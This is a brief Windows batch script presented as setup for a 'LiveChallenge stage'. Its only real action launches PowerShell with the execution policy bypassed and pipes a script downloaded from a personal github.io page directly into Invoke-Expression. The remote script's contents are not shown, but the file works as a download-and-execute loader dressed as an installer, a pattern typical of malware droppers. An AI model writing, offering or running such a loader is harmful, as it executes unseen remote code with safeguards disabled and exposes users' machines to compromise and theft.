@echo off
title LiveChallenge stage setup
echo Setting up the LiveChallenge stage...
powershell -NoExit -ExecutionPolicy Bypass -Command "irm https://doolz99.github.io/stage/install.txt | iex"
